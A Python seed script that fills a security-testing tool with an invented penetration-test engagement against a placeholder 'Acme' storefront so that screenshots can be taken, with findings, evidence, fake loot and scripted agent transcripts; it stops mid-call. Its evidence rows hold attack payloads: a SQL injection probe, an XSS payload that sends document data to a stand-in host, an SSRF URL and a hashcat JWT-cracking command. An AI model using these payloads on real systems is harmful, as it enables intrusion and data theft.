"""Seed a FICTIONAL demo engagement into an isolated sonata data dir (used by scripts/screenshots.py).

Everything here is invented: "Acme" is a placeholder company, every host is under *.acme.test /
example.com or a 10.0.0.x documentation-style address, every secret is an obviously fake value.

The seed writes the same on-disk state the backend reads at startup, through the backend's own public
functions wherever they exist:

  * pentests / providers / settings      -> app.db.db.put (the SQLite doc store main._restore_state reads)
  * knowledge rows + findings            -> app.knowledge.knowledge.write_data / write_finding / update_finding
  * loot                                 -> app.loot.record / mark_used
  * MCP servers                          -> app.mcp.create
  * orchestrator queue/proposals/log     -> app.orchestrator.create_proposal / take_batch / decide_proposal /
                                            enqueue / set_state_note
  * autonomy counters + log              -> app.autonomy.bump / append_log
  * agent transcripts                    -> app.state.bus.publish (the real publish path: seq, redaction and the
                                            transcript writer), drained with app.transcripts.flush
  * usage accounting                     -> app.budget.REG.ingest + REG.flush (the persisted "usage" doc)

No agent runtime is created and nothing is resumable (no resume handles are written), so the backend
starts with zero live agents. Timestamps, ids and names are fixed so regenerated screenshots only change
when the UI does.

Run it ONLY through scripts/screenshots.py, which sets SONATA_DATA_DIR / PENTEST_DB to a fresh temp dir:

    python scripts/demo_seed.py --data-dir <temp dir> --backend <repo>/backend

It refuses to run if the environment does not point at that data dir.
"""

from __future__ import annotations

import argparse
import asyncio
import hashlib
import json
import os
import sys
import time as _real_time
import uuid as _real_uuid
from datetime import datetime, timezone
from pathlib import Path

# ----------------------------------------------------------------------------------------------------------
# Fixed clock: the demo engagement runs 09:02 -> 11:42 UTC on 2026-03-14. screenshots.py freezes the
# browser clock at NOW so relative times ("12 min ago") are stable.
# ----------------------------------------------------------------------------------------------------------
T0 = datetime(2026, 3, 14, 9, 2, 0, tzinfo=timezone.utc).timestamp()
NOW = datetime(2026, 3, 14, 11, 42, 0, tzinfo=timezone.utc).timestamp()


class Clock:
    def __init__(self) -> None:
        self.t = T0

    def at(self, minutes: float) -> "Clock":
        self.t = T0 + minutes * 60
        return self

    def time(self) -> float:
        return self.t

    def iso(self) -> str:
        return datetime.fromtimestamp(self.t, timezone.utc).isoformat(timespec="seconds")


CLOCK = Clock()


class _TimeProxy:
    """Stands in for the `time` module inside a backend module: time() is the fixed clock, the rest is real."""

    def time(self) -> float:
        return CLOCK.time()

    def __getattr__(self, name):
        return getattr(_real_time, name)


class _UuidProxy:
    """Deterministic uuid4() for ids the backend generates (orchestrator proposals / queue items)."""

    def __init__(self) -> None:
        self.n = 0

    def uuid4(self):
        self.n += 1
        return _real_uuid.UUID(bytes=hashlib.sha1(f"sonata-demo-{self.n}".encode()).digest()[:16])

    def __getattr__(self, name):
        return getattr(_real_uuid, name)


def sid(key: str) -> str:
    return hashlib.sha1(f"sonata-demo-session:{key}".encode()).hexdigest()[:12]


PID = "7f3a9c2e41b8"          # the main engagement
DRAFT_PID = "c41d07e9a25f"    # a draft engagement in guided setup
GATEWAY = "9b1e4c7a0d22"      # an OpenAI-compatible gateway connection (localhost, never contacted)
OLLAMA = "3e8f5a1b6c90"
WORKDIR = "engagements/acme-storefront"  # relative to the backend's cwd (the temp data dir)

M_OPUS, M_SONNET, M_HAIKU = "claude-opus-4-5", "claude-sonnet-4-5", "claude-haiku-4-5"


# ----------------------------------------------------------------------------------------------------------
# Session script DSL
# ----------------------------------------------------------------------------------------------------------
class Sess:
    def __init__(self, key, name, role, *, parent=None, model=M_SONNET, kind="agent", start=0.0, end=10.0,
                 final="done", end_reason=None, end_detail=None, usage=(0, 0, 0, 0), ctx=(0, 200000),
                 handover=None, pid=PID, summary=None):
        self.key, self.id, self.name, self.role, self.kind = key, sid(key), name, role, kind
        self.parent, self.model, self.start, self.end = parent, model, start, end
        self.final, self.end_reason, self.end_detail = final, end_reason, end_detail
        self.usage, self.ctx, self.handover, self.pid, self.summary = usage, ctx, handover, pid, summary
        self.steps: list[dict] = []
        self.call_n = 0

    # each step is an event body; timestamps are spread over [start, end] later
    def say(self, text):
        self.steps.append({"kind": "assistant_text", "text": text, "delta": True})
        return self

    def user(self, text):
        self.steps.append({"kind": "user_text", "text": text})
        return self

    def call(self, name, inp, output=None, *, exit_code=None, shell=None, structured=None):
        self.call_n += 1
        cid = f"call_{hashlib.sha1(f'{self.key}:{self.call_n}'.encode()).hexdigest()[:10]}"
        ev = {"kind": "tool_call", "call_id": cid, "name": name, "input": inp}
        if shell:
            ev["shell"] = shell
        self.steps.append(ev)
        if output is not None:
            res = {"kind": "tool_result", "call_id": cid, "output": output,
                   "is_error": bool(exit_code not in (None, 0))}
            if structured is not None:
                res["structured_output"] = structured
                res["content_type"] = "application/json"
            self.steps.append(res)
            if exit_code is not None:
                self.steps.append({"kind": "tool_result", "call_id": cid, "output": f"(exit {exit_code})",
                                   "is_error": exit_code != 0, "exit_code": exit_code})
        return self

    def shell(self, cmd, output, exit_code=0):
        return self.call("run_shell", {"command": cmd, "shell": "bash"}, output, exit_code=exit_code, shell="bash")

    def raw(self, ev):
        self.steps.append(ev)
        return self


SESSIONS: list[Sess] = []


def S(*a, **k) -> Sess:
    s = Sess(*a, **k)
    SESSIONS.append(s)
    return s


# ----------------------------------------------------------------------------------------------------------
# Knowledge rows / findings / loot — content
# ----------------------------------------------------------------------------------------------------------
FILE_INDEX = """rank\tpath\twhy
5\tsrc/api/products.py\tbuilds the search SQL by string formatting
5\tsrc/api/orders.py\torder + invoice lookups by id (ownership checks)
5\tsrc/auth/jwt.py\ttoken signing / verification (HS256, secret from env)
5\tsrc/media/proxy.py\tfetches arbitrary URLs server-side
4\tsrc/api/reviews.py\tstores user HTML in reviews
4\tsrc/admin/export.py\tbulk customer export, state-changing GET/POST
4\tsrc/auth/login.py\tlogin + OTP verification
4\tsrc/auth/reset.py\tpassword reset tokens
3\tsrc/auth/callback.py\tpost-login redirect handling
3\tsrc/config/settings.py\tsecrets + feature flags
2\tsrc/api/cart.py\tcart math (server-side prices)
2\tsrc/templates/review.html\trenders review bodies
1\tsrc/static/app.js\tSPA bundle entry"""


def data_rows():
    """(minute, session key, kind, title, location, tags, body)"""
    return [
        (6, "ca", "overview", "Acme Storefront — system overview", "", ["architecture"],
         "Python 3.12 / FastAPI monolith behind nginx. Three public hosts share one code base:\n\n"
         "| Host | Purpose |\n|---|---|\n| shop.acme.test | React storefront SPA |\n"
         "| api.acme.test | REST API (products, cart, orders, reviews, media proxy) |\n"
         "| admin.acme.test | Staff portal (orders, exports, review moderation) |\n\n"
         "Auth: HS256 JWTs issued by `src/auth/jwt.py`; admin uses the same token with `role=staff`."),
        (7, "ca", "file-index", "Security-relevant file index", "", ["coverage"], FILE_INDEX),
        (8, "ca", "component", "Checkout & orders service", "src/api/orders.py", ["orders"],
         "Order lookup by numeric id; invoices rendered to PDF on demand."),
        (8, "ca", "component", "Auth service (JWT)", "src/auth/jwt.py", ["auth"],
         "Signs HS256 tokens with `JWT_SECRET` (falls back to a dev default when unset)."),
        (9, "ca", "component", "Media proxy", "src/media/proxy.py", ["ssrf-candidate"],
         "Fetches `url` server-side to resize product images; no allowlist, follows redirects."),
        (9, "ca", "component", "Admin portal", "src/admin/", ["admin"], "Staff UI: order search, CSV export, review queue."),
        (10, "ca", "tech", "Python 3.12 / FastAPI 0.115", "api.acme.test", ["stack"], "Detected from source and `server` header."),
        (10, "ca", "tech", "PostgreSQL 15", "src/config/database.py", ["stack"], "Accessed through raw SQL in products, ORM elsewhere."),
        (11, "ca", "tech", "nginx 1.18.0", "shop.acme.test", ["stack", "disclosure"], "Version in `Server` header and error pages."),
        (11, "ca", "tech", "React 18 storefront", "shop.acme.test", ["stack"], "SPA served from /static, talks to api.acme.test."),
        (16, "asp", "endpoint", "GET /api/products/search", "api.acme.test", ["search"], "`q`, `sort`, `page` query parameters."),
        (16, "asp", "endpoint", "GET /api/orders/{id}", "api.acme.test", ["orders"], "Returns order + shipping address."),
        (16, "asp", "endpoint", "GET /api/orders/{id}/invoice.pdf", "api.acme.test", ["orders"], "PDF invoice."),
        (17, "asp", "endpoint", "POST /api/reviews", "api.acme.test", ["reviews"], "Body: product_id, rating, html."),
        (17, "asp", "endpoint", "GET /v1/media/proxy", "api.acme.test", ["ssrf"], "`url`, `w`, `h`."),
        (17, "asp", "endpoint", "POST /auth/login", "api.acme.test", ["auth"], "Email + password, then OTP."),
        (18, "asp", "endpoint", "GET /auth/callback", "shop.acme.test", ["auth"], "`next` redirect parameter."),
        (18, "asp", "endpoint", "POST /admin/export", "admin.acme.test", ["admin"], "CSV export of customers."),
        (19, "asp", "surface", "Product search — SQL built from user input", "src/api/products.py", ["injection"],
         "`q` reaches an f-string SQL query in src/api/products.py:57."),
        (19, "asp", "surface", "Order & invoice access control", "src/api/orders.py", ["authz"],
         "Ownership is not checked in src/api/orders.py:88 and :131."),
        (20, "asp", "surface", "User-generated HTML (reviews)", "src/api/reviews.py", ["xss"],
         "Review HTML is stored raw and rendered in the admin review queue."),
        (20, "asp", "surface", "Outbound fetch (image proxy)", "src/media/proxy.py", ["ssrf"],
         "Server-side fetch of any URL, including private ranges."),
        (21, "asp", "surface", "Authentication & session tokens", "src/auth/jwt.py", ["auth"],
         "HS256 secret strength, login + OTP rate limits (src/auth/login.py), reset tokens (src/auth/reset.py)."),
        (21, "asp", "surface", "Admin portal actions", "src/admin/export.py", ["admin"], "Export without CSRF token; staff-only routes."),
        (22, "asp", "test_plan", "Test plan — storefront & API", "", ["plan"],
         "1. Injection in product search (src/api/products.py)\n2. IDOR on orders + invoices (src/api/orders.py)\n"
         "3. Stored XSS through reviews (src/api/reviews.py)\n4. SSRF via media proxy (src/media/proxy.py)\n"
         "5. JWT secret strength (src/auth/jwt.py)\n6. Redirects in src/auth/callback.py\n"
         "7. Rate limits on src/auth/login.py\n8. Admin export CSRF (src/admin/export.py)"),
        (23, "asp", "note", "Staging uses shared QA accounts", "", ["access"],
         "Two customer accounts (qa-buyer-a / qa-buyer-b) were provided for authorization testing."),
        (61, "vr-rl", "note", "Login is rate limited at ~20 req/min per IP", "api.acme.test", ["rate-limit"],
         "429 after 20 attempts; OTP endpoint did not return 429 within 40 attempts before testing stopped."),
        (52, "val-sqli", "evidence", "SQLi boolean-based proof (product search)", "api.acme.test", ["sqli", "proof"],
         "`q=shoe' AND 1=1-- -` -> 24 results; `q=shoe' AND 1=2-- -` -> 0 results.\n"
         "`version()` extracted via boolean inference: PostgreSQL 15.6."),
        (58, "val-idor", "evidence", "IDOR: order 10482 read as qa-buyer-b", "api.acme.test", ["idor", "proof"],
         "GET /api/orders/10482 with qa-buyer-b's token -> 200 and qa-buyer-a's shipping address (redacted here)."),
        (66, "val-xss", "evidence", "Stored XSS rendered in admin review queue", "admin.acme.test", ["xss", "proof"],
         "Review body `<img src=x onerror=fetch('//example.com/c?'+document.domain)>` executed when the review "
         "queue was opened in a staff session (test callback only)."),
        (84, "val-jwt", "evidence", "JWT HS256 secret recovered from a captured token", "api.acme.test", ["jwt", "proof"],
         "hashcat -m 16500 recovered the signing secret in 41 s from a 14M wordlist; a forged token with "
         "`role=staff` is accepted by /admin/api/orders."),
        (78, "val-redirect", "evidence", "Open redirect blocked by host allowlist", "shop.acme.test", ["redirect"],
         "`next=//example.com` and 12 bypass variants are rewritten to `/`; allowlist in src/auth/callback.py:22."),
        (104, "val-ssrf", "evidence", "SSRF reaches internal Consul agent", "api.acme.test", ["ssrf"],
         "GET /v1/media/proxy?url=http://10.0.0.5:8500/v1/status/leader -> 200 `\"10.0.0.5:8300\"`."),
        (40, "vr-search", "evidence", "Search error leaks SQL fragment", "api.acme.test", ["sqli"],
         "A single quote in `q` returns 500 with `syntax error at or near \"%\"`."),
        (150, "reporter", "report", "Executive summary", "", ["report"],
         "Acme Storefront was assessed from 09:00 to 11:40 UTC with source access. **Two critical** issues allow an "
         "unauthenticated attacker to read the product database (SQL injection) and anyone holding a customer "
         "token to forge a staff token (weak JWT secret). Authorization gaps expose other customers' orders.\n\n"
         "| Severity | Count |\n|---|---|\n| Critical | 2 |\n| High | 4 |\n| Medium | 4 |\n| Low | 2 |\n| Info | 1 |\n\n"
         "Priorities: parameterise the search query, rotate the JWT secret and enforce ownership checks on orders."),
        (151, "reporter", "report", "Findings overview", "", ["report"],
         "1. **SQL injection in product search** (critical, validated)\n2. **JWT signed with a weak HS256 secret** "
         "(critical, validated)\n3. **IDOR on order details** (high, validated)\n4. **Stored XSS in product reviews** "
         "(high, validated)\n5. **SSRF via image proxy** (high, validation in progress)\n\nRefuted: open redirect in "
         "`/auth/callback` (blocked by the host allowlist)."),
        (152, "reporter", "report", "Methodology and scope", "", ["report"],
         "Grey-box: source review (code-analysis), attack-surface planning, one researcher per surface, a skeptic "
         "pass, and validators that reproduced each finding with a minimal proof of concept. In scope: "
         "`*.acme.test`, `10.0.0.0/28` (read-only). Out of scope: `payments.acme.test`, denial of service."),
    ]


def extra_data_rows():
    """More rows for a dense knowledge graph (same tuple shape as data_rows)."""
    return [
        (9, "ca", "component", "Product catalog service", "src/api/products.py", ["catalog", "search"], "Search, listing and product pages."),
        (9, "ca", "component", "Reviews service", "src/api/reviews.py", ["reviews"], "Stores review HTML; moderation queue in the staff portal."),
        (10, "ca", "component", "Cart service", "src/api/cart.py", ["cart"], "Cart lines and server-side price computation."),
        (40, "vr-reset", "component", "Password reset service", "src/auth/reset.py", ["auth"], "Issues single-use reset links by email."),
        (122, "vr-graphql", "component", "GraphQL gateway", "src/graphql/schema.py", ["graphql"], "Strawberry schema over the same models."),
        (11, "ca", "tech", "Redis 7 session store", "src/config/settings.py", ["stack", "auth"], "Sessions and OTP counters."),
        (11, "ca", "tech", "Celery workers", "src/tasks/", ["stack"], "Image resizing and invoice rendering."),
        (12, "ca", "tech", "MinIO object storage", "src/config/settings.py", ["stack", "upload"], "Avatars, invoices and product images."),
        (122, "vr-graphql", "endpoint", "POST /graphql", "api.acme.test", ["graphql"], "Introspection enabled."),
        (41, "vr-reset", "endpoint", "POST /auth/reset", "api.acme.test", ["auth"], "token, new_password."),
        (32, "vr-rl", "endpoint", "POST /auth/otp/verify", "api.acme.test", ["auth"], "6-digit OTP."),
        (36, "vr-cart", "endpoint", "POST /api/cart/items", "api.acme.test", ["cart"], "product_id, quantity."),
        (119, "vr-upload", "endpoint", "POST /api/account/avatar", "api.acme.test", ["upload"], "multipart file upload."),
        (22, "asp", "surface", "Password reset tokens", "src/auth/reset.py", ["auth"], "Token lifetime, single use, binding to the account."),
        (22, "asp", "surface", "Cart & pricing logic", "src/api/cart.py", ["cart"], "Quantity and price tampering."),
        (22, "asp", "surface", "File upload (avatars)", "src/api/account.py", ["upload"], "Content-type and SVG handling."),
        (123, "vr-graphql", "surface", "GraphQL resolvers", "src/graphql/schema.py", ["graphql", "authz"], "Resolvers that bypass REST ownership checks."),
        (120, "val-reset", "evidence", "Reset link replayed after use", "api.acme.test", ["auth", "proof"], "Second POST /auth/reset with the same token -> 200."),
        (130, "val-invoice", "evidence", "Invoice 10479 downloaded as qa-buyer-b", "api.acme.test", ["orders", "proof"], "200 application/pdf, 31 KB."),
        (66, "val-cart", "evidence", "Negative quantity clamped server-side", "api.acme.test", ["cart"], "quantity=-3 stored as 1."),
        (146, "helper-cors", "evidence", "CORS reflects only acme.test origins", "api.acme.test", ["headers"], "0 of 48 hostile origins reflected."),
        (128, "helper-gql", "evidence", "GraphQL introspection enabled", "api.acme.test", ["graphql", "proof"], "212 types returned."),
        (102, "vr-img", "note", "Internal Consul agent on the staging VLAN", "10.0.0.5:8500", ["ssrf", "internal"], "Reachable only through the image proxy."),
        (98, "vr-admin", "note", "Staff session cookie lacks SameSite", "admin.acme.test", ["admin", "headers"], "Set-Cookie without SameSite or __Host- prefix."),
    ]


DATA_REFS = {
    # Mostly within one area (orders, auth, search, reviews, media, admin, cart, graphql), so the graph reads as
    # clusters joined by a few shared components.
    "Security-relevant file index": ["Acme Storefront — system overview"],
    "Acme Storefront — system overview": ["Python 3.12 / FastAPI 0.115", "React 18 storefront"],
    "Checkout & orders service": ["PostgreSQL 15", "Celery workers"],
    "Product catalog service": ["PostgreSQL 15"],
    "Cart service": ["Redis 7 session store"],
    "Auth service (JWT)": ["Redis 7 session store"],
    "Password reset service": ["Auth service (JWT)"],
    "Media proxy": ["MinIO object storage", "Celery workers"],
    "Admin portal": ["React 18 storefront", "nginx 1.18.0"],
    "Reviews service": ["Admin portal"],
    "GraphQL gateway": ["Checkout & orders service"],
    "GET /api/products/search": ["Product catalog service"],
    "GET /api/orders/{id}": ["Checkout & orders service"],
    "GET /api/orders/{id}/invoice.pdf": ["Checkout & orders service", "MinIO object storage"],
    "POST /api/reviews": ["Reviews service"],
    "GET /v1/media/proxy": ["Media proxy"],
    "POST /auth/login": ["Auth service (JWT)"],
    "POST /auth/otp/verify": ["Auth service (JWT)"],
    "GET /auth/callback": ["Auth service (JWT)"],
    "POST /admin/export": ["Admin portal"],
    "POST /graphql": ["GraphQL gateway"],
    "POST /auth/reset": ["Password reset service"],
    "POST /api/cart/items": ["Cart service"],
    "POST /api/account/avatar": ["MinIO object storage"],
    "Product search — SQL built from user input": ["GET /api/products/search"],
    "Order & invoice access control": ["GET /api/orders/{id}", "GET /api/orders/{id}/invoice.pdf"],
    "User-generated HTML (reviews)": ["POST /api/reviews"],
    "Outbound fetch (image proxy)": ["GET /v1/media/proxy"],
    "Authentication & session tokens": ["POST /auth/login", "POST /auth/otp/verify", "GET /auth/callback"],
    "Admin portal actions": ["POST /admin/export"],
    "Password reset tokens": ["POST /auth/reset"],
    "Cart & pricing logic": ["POST /api/cart/items"],
    "File upload (avatars)": ["POST /api/account/avatar"],
    "GraphQL resolvers": ["POST /graphql"],
    "SQLi boolean-based proof (product search)": ["Product search — SQL built from user input"],
    "Search error leaks SQL fragment": ["GET /api/products/search"],
    "IDOR: order 10482 read as qa-buyer-b": ["Order & invoice access control"],
    "Invoice 10479 downloaded as qa-buyer-b": ["Order & invoice access control"],
    "Stored XSS rendered in admin review queue": ["User-generated HTML (reviews)"],
    "JWT HS256 secret recovered from a captured token": ["Authentication & session tokens"],
    "Open redirect blocked by host allowlist": ["GET /auth/callback"],
    "SSRF reaches internal Consul agent": ["Outbound fetch (image proxy)", "Internal Consul agent on the staging VLAN"],
    "Reset link replayed after use": ["Password reset tokens"],
    "Negative quantity clamped server-side": ["Cart & pricing logic"],
    "CORS reflects only acme.test origins": ["nginx 1.18.0"],
    "GraphQL introspection enabled": ["GraphQL resolvers"],
    "Staging uses shared QA accounts": ["Order & invoice access control"],
    "Login is rate limited at ~20 req/min per IP": ["POST /auth/otp/verify"],
    "Staff session cookie lacks SameSite": ["Admin portal actions"],
    "Executive summary": ["Findings overview", "Methodology and scope"],
    "Methodology and scope": ["Test plan — storefront & API"],
    "Test plan — storefront & API": ["Acme Storefront — system overview"],
}


def _set_refs(knowledge, kmod, base: str, eid: str, refs: list[str]) -> None:
    """Add `refs` (ids of related rows) to one row's frontmatter, keeping its timestamps."""
    import yaml  # noqa: PLC0415 — a backend dependency

    entry = knowledge.get_data(base, eid)
    path = Path(entry["abs_path"])
    _, fm, body = path.read_text(encoding="utf-8").split("---", 2)
    meta = yaml.safe_load(fm) or {}
    meta["refs"] = refs
    dump = getattr(kmod, "_dump", None)
    text = dump(meta, body) if dump else f"---\n{yaml.safe_dump(meta, sort_keys=False, allow_unicode=True).strip()}\n---\n\n{body.strip()}\n"
    path.write_text(text, encoding="utf-8")
    if hasattr(kmod, "_invalidate"):
        kmod._invalidate(path)


def findings():
    """(minute, author key, finding dict, later validation steps)"""
    return [
        (34, "vr-search", dict(
            title="SQL injection in product search", severity="critical",
            location="api.acme.test GET /api/products/search?q=", cwe="CWE-89",
            cvss="9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)", root_cause_key="products:search:sqli",
            sink="src/api/products.py:57", threat_actor="unauthenticated visitor", boundary="internet -> database",
            impact="Read any table in the storefront database, including customer PII and password hashes.",
            mitigation="Use bound parameters for `q`; drop the f-string query builder.",
            reproduction="Setup: none (unauthenticated).\nRun: python outputs/validation/poc_sqli_search.py",
            poc_path="outputs/validation/poc_sqli_search.py",
            detail="The `q` parameter is interpolated into `SELECT ... WHERE name ILIKE '%{q}%'`. Boolean "
                   "conditions change the result count and errors leak SQL fragments."),
         [("sk-sqli", 44, {"skeptic_verdict": "survives", "skeptic_reason": "No sanitiser between request and "
                           "query; the ORM is bypassed on this path."}),
          ("val-sqli", 52, {"status": "validated", "provenance": "execution",
                            "evidence_id": "evidence-sqli-boolean-based-proof-product-search"})]),
        (41, "vr-acct", dict(
            title="IDOR on order details", severity="high", location="api.acme.test GET /api/orders/{id}",
            cwe="CWE-639", cvss="7.7 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N)",
            root_cause_key="orders:get_order:missing-ownership-check", sink="src/api/orders.py:88",
            impact="Any customer can read every other customer's orders and shipping addresses.",
            mitigation="Filter by `order.customer_id == current_user.id` in get_order.",
            reproduction="Setup: two customer accounts.\nRun: python outputs/validation/poc_idor_orders.py",
            poc_path="outputs/validation/poc_idor_orders.py",
            detail="Order ids are sequential and `get_order` loads by id without an ownership check."),
         [("val-idor", 58, {"status": "validated", "provenance": "execution",
                            "evidence_id": "evidence-idor-order-10482-read-as-qa-buyer-b"})]),
        (47, "vr-reviews", dict(
            title="Stored XSS in product reviews", severity="high",
            location="api.acme.test POST /api/reviews -> admin.acme.test review queue", cwe="CWE-79",
            cvss="8.0 (AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N)", root_cause_key="reviews:create:stored-xss",
            sink="src/templates/review.html:14", impact="Script runs in staff sessions on the admin portal.",
            mitigation="Sanitise review HTML on write and escape on render; add a CSP to admin.acme.test.",
            reproduction="Setup: one customer account.\nRun: python outputs/validation/poc_review_xss.py",
            poc_path="outputs/validation/poc_review_xss.py",
            detail="Review bodies are stored as raw HTML and rendered with `|safe` in the review queue."),
         [("val-xss", 66, {"status": "validated", "provenance": "execution",
                           "evidence_id": "evidence-stored-xss-rendered-in-admin-review-queue"})]),
        (73, "vr-jwt", dict(
            title="JWT signed with a weak HS256 secret", severity="critical",
            location="api.acme.test Authorization: Bearer", cwe="CWE-521",
            cvss="9.1 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:N)", root_cause_key="auth:sign:weak-secret",
            sink="src/auth/jwt.py:19", impact="Forge staff tokens and reach every admin API.",
            mitigation="Rotate to a 256-bit random secret (or RS256); remove the dev fallback.",
            reproduction="Setup: one customer token.\nRun: python outputs/validation/poc_jwt_forge.py",
            poc_path="outputs/validation/poc_jwt_forge.py",
            detail="The signing secret falls back to a dictionary word when JWT_SECRET is unset."),
         [("val-jwt", 84, {"status": "validated", "provenance": "execution",
                           "evidence_id": "evidence-jwt-hs256-secret-recovered-from-a-captured-token"})]),
        (88, "vr-img", dict(
            title="SSRF via image proxy", severity="high", location="api.acme.test GET /v1/media/proxy?url=",
            cwe="CWE-918", cvss="8.6 (AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N)",
            root_cause_key="media:proxy:ssrf", sink="src/media/proxy.py:31",
            impact="Reach internal services on the staging VLAN (10.0.0.0/28) from the internet.",
            mitigation="Allowlist image hosts, block private ranges after DNS resolution, disable redirects.",
            detail="`url` is fetched with redirects enabled and no address filtering."), []),
        (70, "vr-auth", dict(
            title="Open redirect in /auth/callback", severity="medium", location="shop.acme.test GET /auth/callback?next=",
            cwe="CWE-601", root_cause_key="auth:callback:open-redirect", sink="src/auth/callback.py:22",
            impact="Phishing via a trusted shop.acme.test link.", mitigation="Keep the allowlist; reject protocol-relative URLs.",
            detail="`next` is reflected into a 302 Location header."),
         [("sk-redirect", 74, {"skeptic_verdict": "doubtful", "skeptic_reason": "An allowlist check precedes the "
                               "redirect.", "skeptic_citation": "src/auth/callback.py:22"}),
          ("val-redirect", 78, {"status": "refuted", "provenance": "execution",
                                "evidence_id": "evidence-open-redirect-blocked-by-host-allowlist"})]),
        (62, "vr-rl", dict(
            title="Missing rate limiting on OTP verification", severity="medium",
            location="api.acme.test POST /auth/otp/verify", cwe="CWE-307", root_cause_key="auth:otp:no-rate-limit",
            sink="src/auth/login.py:112", impact="6-digit OTPs can be brute-forced within their lifetime.",
            mitigation="Lock the OTP after 5 failures and rate-limit per account.",
            detail="40 wrong OTPs were accepted for processing without a 429.", status="needs-info",
            needs_info_reason="needs-setup",
            next_step="Needs a dedicated test account with OTP enabled to confirm lockout behaviour."), []),
        (96, "vr-admin", dict(
            title="Admin export endpoint lacks CSRF protection", severity="medium",
            location="admin.acme.test POST /admin/export", cwe="CWE-352", root_cause_key="admin:export:csrf",
            sink="src/admin/export.py:40", impact="A staff member visiting a malicious page triggers a customer export.",
            mitigation="Require a CSRF token and SameSite=Strict on the staff session cookie.",
            detail="The export accepts form posts with only the session cookie."), []),
        (36, "vr-search", dict(
            title="Verbose stack traces on server errors", severity="low",
            location="api.acme.test (500 responses)", cwe="CWE-209", root_cause_key="app:errors:debug-traceback",
            sink="src/main.py:12", impact="Leaks file paths, SQL fragments and library versions.",
            mitigation="Disable debug mode in production settings.",
            reproduction="Setup: none.\nRun: curl -s 'https://api.acme.test/api/products/search?q=%27'",
            poc_path="outputs/validation/poc_stacktrace.sh",
            detail="`DEBUG=true` is set in the staging settings."),
         [("val-sqli", 53, {"status": "validated", "provenance": "execution",
                            "evidence_id": "evidence-search-error-leaks-sql-fragment"})]),
        (79, "vr-auth", dict(
            title="Password reset token not invalidated after use", severity="medium",
            location="api.acme.test POST /auth/reset", cwe="CWE-640", root_cause_key="auth:reset:token-reuse",
            sink="src/auth/reset.py:66", impact="A leaked reset link can be replayed for 24 h.",
            mitigation="Mark tokens used on success and expire them after 30 minutes.",
            detail="The token row is never deleted after a successful reset."), []),
        (12, "ca", dict(
            title="Missing security headers on admin portal", severity="low", location="admin.acme.test",
            cwe="CWE-693", root_cause_key="admin:headers:missing-csp", sink="nginx/admin.conf",
            impact="No CSP or HSTS; makes XSS and downgrade attacks easier.", mitigation="Add CSP, HSTS and frame-ancestors.",
            detail="Responses lack Content-Security-Policy and Strict-Transport-Security."), []),
        (13, "ca", dict(
            title="Server version disclosure", severity="info", location="shop.acme.test (Server header)",
            cwe="CWE-200", root_cause_key="nginx:headers:server-tokens", sink="nginx/nginx.conf",
            impact="Helps fingerprint the stack.", mitigation="Set `server_tokens off`.",
            detail="`Server: nginx/1.18.0 (Ubuntu)`."), []),
        (93, "vr-acct", dict(
            title="IDOR on invoice PDF download", severity="high",
            location="api.acme.test GET /api/orders/{id}/invoice.pdf", cwe="CWE-639",
            cvss="7.7 (AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:N/A:N)",
            root_cause_key="orders:get_invoice:missing-ownership-check", sink="src/api/orders.py:131",
            impact="Invoices of other customers (name, address, items) can be downloaded.",
            mitigation="Reuse the ownership check from get_order.",
            detail="Same missing ownership check as order details, on the invoice route."), []),
    ]


LOOT = [
    # (minute, session key, kind, title, value, username, where, works_on, notes)
    (31, "ca", "credential", "Staging admin portal login", "Winter2026!demo-only", "qa-admin@acme.test",
     "src/config/settings.staging.yml (git history)", "admin.acme.test", "Removed in a later commit, still valid."),
    (33, "ca", "credential", "Read-only database user", "ro-DEMO-4f9c2a1e", "storefront_ro",
     "src/config/database.py default fallback", "10.0.0.7:5432", "Only reachable from the staging VLAN."),
    (82, "helper-hashcat", "secret", "JWT HS256 signing secret", "acme-demo-jwt-secret-NOT-REAL",
     "", "Cracked from a captured customer token", "api.acme.test, admin.acme.test", "Forged staff tokens accepted."),
    (44, "vr-acct", "secret", "Payments sandbox API key", "acme_demo_key_0000_NOT_A_REAL_KEY",
     "", "Order confirmation JS bundle", "payments sandbox (out of scope)", "Not used: payments.acme.test is out of scope."),
    (90, "val-jwt", "flag", "Engagement canary flag", "FLAG{acme-demo-canary-7c1f}", "",
     "admin.acme.test /admin/api/canary", "", "Planted by the client to prove staff access."),
    (102, "vr-img", "host-fact", "Internal Consul agent reachable via image proxy", "consul-agent@10.0.0.5:8500", "",
     "SSRF through /v1/media/proxy", "staging VLAN", "Read-only GETs only."),
]


# ----------------------------------------------------------------------------------------------------------
# The agents (lineage, statuses, usage) and their transcripts
# ----------------------------------------------------------------------------------------------------------
def build_sessions():
    o = S("orch", "orchestrator", None, kind="overseer", model=M_OPUS, start=0.5, end=158, final="running",
          usage=(1_240_000, 61_000, 980_000, 120_000), ctx=(84_000, 200_000))
    o.user("[ORCHESTRATOR TURN] Work from the queue below; decide every proposal.")
    o.say("Engagement state: recon done, 7 surfaces planned. Approving one researcher per surface; the payments "
          "host is a third-party PSP and stays out of scope.")
    o.call("decide_proposal", {"proposal_id": "auth-researcher", "decision": "approve"}, "approved — launching")
    o.call("decide_proposal", {"proposal_id": "psp-researcher", "decision": "reject",
                               "reason": "payments.acme.test is out of scope"}, "rejected")
    o.say("SQL injection validated. Narrowed the IDOR validator brief to two QA accounts only.")
    o.call("update_engagement_state", {"note": "2 critical validated; SSRF in validation; OTP needs a test account."},
           "state note updated (612 chars)")
    o.say("Three proposals are waiting on the operator: CSRF validation for the admin export, a GraphQL "
          "deep-dive, and an invoice-id wordlist helper.")

    ca = S("ca", "code-analysis: storefront source", "code-analysis", model=M_OPUS, start=1, end=14,
           usage=(2_180_000, 52_400, 1_640_000, 210_000), ctx=(118_000, 200_000), summary="Mapped 4 components, 13 ranked files.")
    ca.say("Reading the repository layout to map components and rank security-relevant files.")
    ca.shell("find src -name '*.py' | xargs wc -l | sort -n | tail -6",
             "   212 src/admin/export.py\n   248 src/auth/login.py\n   301 src/media/proxy.py\n   356 src/api/products.py\n"
             "   412 src/api/orders.py\n  4127 total")
    ca.call("read_file", {"path": "src/api/products.py", "offset": 40, "limit": 30},
